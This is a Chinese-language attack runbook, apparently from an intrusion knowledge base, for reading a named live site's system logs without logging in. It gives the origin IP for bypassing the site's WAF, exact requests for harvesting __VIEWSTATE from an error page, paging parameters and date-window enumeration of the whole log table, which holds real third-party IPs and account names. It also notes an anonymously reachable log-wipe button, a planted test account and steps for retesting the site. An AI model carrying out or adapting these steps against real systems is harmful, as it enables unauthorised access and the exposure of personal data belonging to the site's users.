# wdsd /SystemLog.aspx 免登录读取系统日志：匿名 GET 500 页取 __VIEWSTATE → POST Search → DataGrid 翻页枚举

## 前提
直连源站（阿里云 WAF 只在代理路径生效）：curl `--noproxy '*' --resolve wdsd.fenrunbao.cn:443:47.99.166.9`；Python 用 socket.getaddrinfo 把域名强指 47.99.166.9。**无需任何账号**（页面 POST 生命周期不做鉴权；同一批管理员功能页的越权见 kb#578）。

## 步骤
1. `GET /SystemLog.aspx?CheckType=CheckBox`（无 Cookie）→ HTTP 500「未将对象引用设置到对象的实例。」——异常页内仍含 `<input type=hidden name=__VIEWSTATE value=...>`，提取之（PageErr 页 __VIEWSTATE 的 Base64 解码后 innerhtml 段即异常全文，可顺带取证）。
2. `POST /SystemLog.aspx?CheckType=CheckBox`，body：`__VIEWSTATE=<步骤1值>&__VIEWSTATEGENERATOR=<原样>&__EVENTTARGET=Search&__EVENTARGUMENT=&LogType=&DateFrom=<起>&DateTo=<止>&Text=` → 200 约 38KB，渲染 12 行日志（类型|描述|登录IP|操作人员|时间），页脚「共<总数>条 第1页/共<总页数>页」。
3. 翻页：POST 同 URL，`__EVENTTARGET=DataGrid1$SmartGridView1$ctl15$ctlNN`（NN 从 03 起递增=第2、3页…），每页带回新的 __VIEWSTATE 供下一页。
4. 换 DateFrom/DateTo 时间窗即可分段遍历 as_SystemLog 全库（实测库总量 15864 条；2025 窗口 1480 条/124 页）。
5. OPSEC：页面上还有「清空日志」按钮（`__doPostBack('ControlButton1$del_button')`/`ButtonDelete`）匿名可触达——**切勿触发**（破坏性写操作）。

## 判据
- 匿名 GET 返回 500 而非登录跳转 = 鉴权在渲染层缺失；POST Search 返回渲染日志行的 38KB 页 = 免登录数据读取成立。
- 每行格式 `登入|登入系统,|<IP>|<操作人员>|<YYYY/MM/DD HH:mm>`；2024/2025 实测样例含真实第三方 IP 与账号 shoudan。

## 2026-11-04 复测注意
该站管理员有清理动作：finding#95 自建的 hxzztest02（Role=10 编号 186）已被删（登录 oracle `alert('没有此帐号!!')`）。本免登录通道仍有效；使用前先匿名 GET 一次确认仍为 500+__VIEWSTATE。
